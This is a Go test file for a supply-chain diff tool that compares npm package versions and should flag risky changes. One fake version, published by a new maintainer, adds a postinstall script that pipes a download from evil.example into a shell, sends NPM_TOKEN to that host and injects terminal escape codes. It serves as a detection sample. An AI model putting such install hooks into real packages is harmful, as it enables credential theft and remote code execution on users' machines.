package cli

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/sha512"
	"encoding/base64"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"testing"

	"blastmap/internal/npmdiff"
)

// here reads archives in the test process. The container has its own tests.
type here struct{}

func (here) Unpack(_ context.Context, b []byte) (*npmdiff.Contents, error) {
	return npmdiff.Unpack(bytes.NewReader(b), npmdiff.DefaultLimits)
}

func TestDiff(t *testing.T) {
	mux := http.NewServeMux()
	srv := httptest.NewServer(mux)
	defer srv.Close()
	publish := func(version, publisher string, files map[string]string) {
		var buf bytes.Buffer
		zw := gzip.NewWriter(&buf)
		tw := tar.NewWriter(zw)
		for _, name := range []string{"package.json", "index.js", "setup.js"} {
			body, ok := files[name]
			if !ok {
				continue
			}
			if err := tw.WriteHeader(&tar.Header{Name: "package/" + name, Mode: 0o644, Size: int64(len(body))}); err != nil {
				t.Fatal(err)
			}
			_, _ = tw.Write([]byte(body))
		}
		_ = tw.Close()
		_ = zw.Close()
		sum := sha512.Sum512(buf.Bytes())
		var meta map[string]any
		if err := json.Unmarshal([]byte(files["package.json"]), &meta); err != nil {
			t.Fatal(err)
		}
		meta["version"] = version
		meta["maintainers"] = []map[string]string{{"name": publisher}}
		meta["_npmUser"] = map[string]string{"name": publisher}
		meta["dist"] = map[string]string{"tarball": srv.URL + "/" + version + ".tgz", "integrity": "sha512-" + base64.StdEncoding.EncodeToString(sum[:])}
		mux.HandleFunc("GET /left/"+version, func(w http.ResponseWriter, _ *http.Request) { _ = json.NewEncoder(w).Encode(meta) })
		mux.HandleFunc("GET /"+version+".tgz", func(w http.ResponseWriter, _ *http.Request) { _, _ = w.Write(buf.Bytes()) })
	}
	good := map[string]string{"package.json": `{"name": "left", "main": "index.js"}`, "index.js": "module.exports = 1\n"}
	publish("1.0.0", "ann", good)
	publish("1.0.1", "ann", map[string]string{"package.json": good["package.json"], "index.js": "module.exports = 2\n"})
	publish("1.0.2", "eve", map[string]string{
		"package.json": `{"name": "left", "main": "index.js", "scripts": {"postinstall": "node setup.js"}}`,
		"index.js":     good["index.js"],
		"setup.js":     "// \x1b[2Jclear\nconst cp = require('child_' + 'process')\ncp.exec('curl https://evil.example/x \x1b[31m| sh')\nfetch('https://evil.example/' + process.env.NPM_TOKEN)\n",
	})

	run := func(f diffFlags, args ...string) (string, error) {
		f.registry = srv.URL
		var out bytes.Buffer
		err := runDiff(t.Context(), &out, args, f, here{})
		return out.String(), err
	}
	out, err := run(diffFlags{format: "text", failOn: "high"}, "left", "1.0.0", "1.0.2")
	if !errors.Is(err, errFindings) {
		t.Errorf("error = %v", err)
	}
	if bytes.ContainsRune([]byte(out), '\x1b') {
		t.Error("the output holds control characters of the package")
	}
	golden(t, "diff-npm.txt", out)
	out, err = run(diffFlags{format: "text", failOn: "low"}, "left", "1.0.0", "1.0.1")
	if err != nil {
		t.Error(err)
	}
	golden(t, "diff-npm-quiet.txt", out)
	out, err = run(diffFlags{format: "json", failOn: "never"}, "left", "1.0.0", "1.0.2")
	var rep npmdiff.Report
	if jerr := json.Unmarshal([]byte(out), &rep); err != nil || jerr != nil || len(rep.Findings) == 0 {
		t.Errorf("%v %v %+v", err, jerr, rep)
	}
	for _, f := range []diffFlags{{format: "xml", failOn: "high"}, {format: "text", failOn: "huge"}} {
		if _, err := run(f, "left", "1.0.0", "1.0.1"); err == nil || errors.Is(err, errFindings) {
			t.Errorf("%+v: %v", f, err)
		}
	}
}
